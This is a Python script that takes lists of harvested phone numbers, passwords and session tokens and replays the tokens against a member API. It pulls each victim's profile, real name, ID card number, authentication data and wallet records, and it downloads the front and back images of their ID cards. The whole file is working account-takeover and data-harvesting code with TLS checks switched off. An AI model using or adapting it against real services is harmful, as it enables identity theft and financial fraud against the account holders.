#!/usr/bin/env python3
"""Dump full member profiles for every harvested token.

Usage:
  python3 dump_member_profiles.py hits1.json hits2.json ... \
      --base https://203.0.113.10:8088 --site xx4 --out member_dump.json

Each hit object needs at least {"phone", "token"}; "pw" is carried through.
Pulls index + six/info + authinfo + wallet, and downloads the ID card
front/back images (public CDN URLs) into --idcards.
Handles the UTF-8 BOM that Chinese PHP APIs prepend to JSON.
"""
import argparse
import json
import os
import sys

import requests
import urllib3

urllib3.disable_warnings()


def load_hits(paths):
    seen = {}
    for path in paths:
        try:
            data = json.load(open(path, encoding="utf-8-sig"))
        except Exception as exc:  # noqa: BLE001 - report and continue
            print(f"skip {path}: {exc}", file=sys.stderr)
            continue
        for hit in data:
            phone = hit.get("phone")
            if phone and phone not in seen:
                seen[phone] = hit
    return list(seen.values())


def api_post(base, path, body):
    resp = requests.post(base.rstrip("/") + path, json=body, verify=False, timeout=15)
    return json.loads(resp.content.decode("utf-8-sig"))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("hits", nargs="+")
    ap.add_argument("--base", required=True, help="API base, e.g. https://203.0.113.10:8088")
    ap.add_argument("--site", required=True, help="site code sent with token, e.g. xx4")
    ap.add_argument("--out", default="member_dump.json")
    ap.add_argument("--idcards", default="idcards", help="directory for ID card images (empty to skip)")
    args = ap.parse_args()

    rows = load_hits(args.hits)
    out = []
    for hit in rows:
        rec = {
            "phone": hit.get("phone"),
            "password": hit.get("pw"),
            "token": hit.get("token"),
            "login": hit,
        }
        for path, key in (
            ("/api/user/index", "profile"),
            ("/api/six/info", "six"),
            ("/api/user/authinfo", "authinfo"),
            ("/api/user/wallet", "wallet"),
        ):
            try:
                rec[key] = api_post(args.base, path, {"token": hit["token"], "site": args.site}).get("data")
            except Exception as exc:  # noqa: BLE001 - keep the dump partial, do not abort
                rec[key] = "ERR " + str(exc)[:80]
        auth = rec.get("authinfo") or {}
        if args.idcards and isinstance(auth, dict):
            os.makedirs(args.idcards, exist_ok=True)
            for side, key in (("front", "sfzf_image_url"), ("back", "sfzz_image_url")):
                url = auth.get(key)
                if not url:
                    continue
                try:
                    blob = requests.get(url, verify=False, timeout=20).content
                    path = os.path.join(args.idcards, f"{rec['phone']}_{side}.jpg")
                    open(path, "wb").write(blob)
                    rec[f"idcard_{side}"] = path
                except Exception as exc:  # noqa: BLE001
                    rec[f"idcard_{side}"] = "ERR " + str(exc)[:80]
        out.append(rec)

    json.dump(out, open(args.out, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    print(f"accounts={len(out)} -> {args.out}")
    for rec in out[:5]:
        profile = rec.get("profile") or {}
        six = rec.get("six") or {}
        member = six.get("member") or {}
        print(
            rec["phone"],
            {k: profile.get(k) for k in ("realname", "cardno", "group_id")},
            "jinte", member.get("jinte"),
            "wallets", len(rec.get("wallet") or []),
        )


if __name__ == "__main__":
    main()
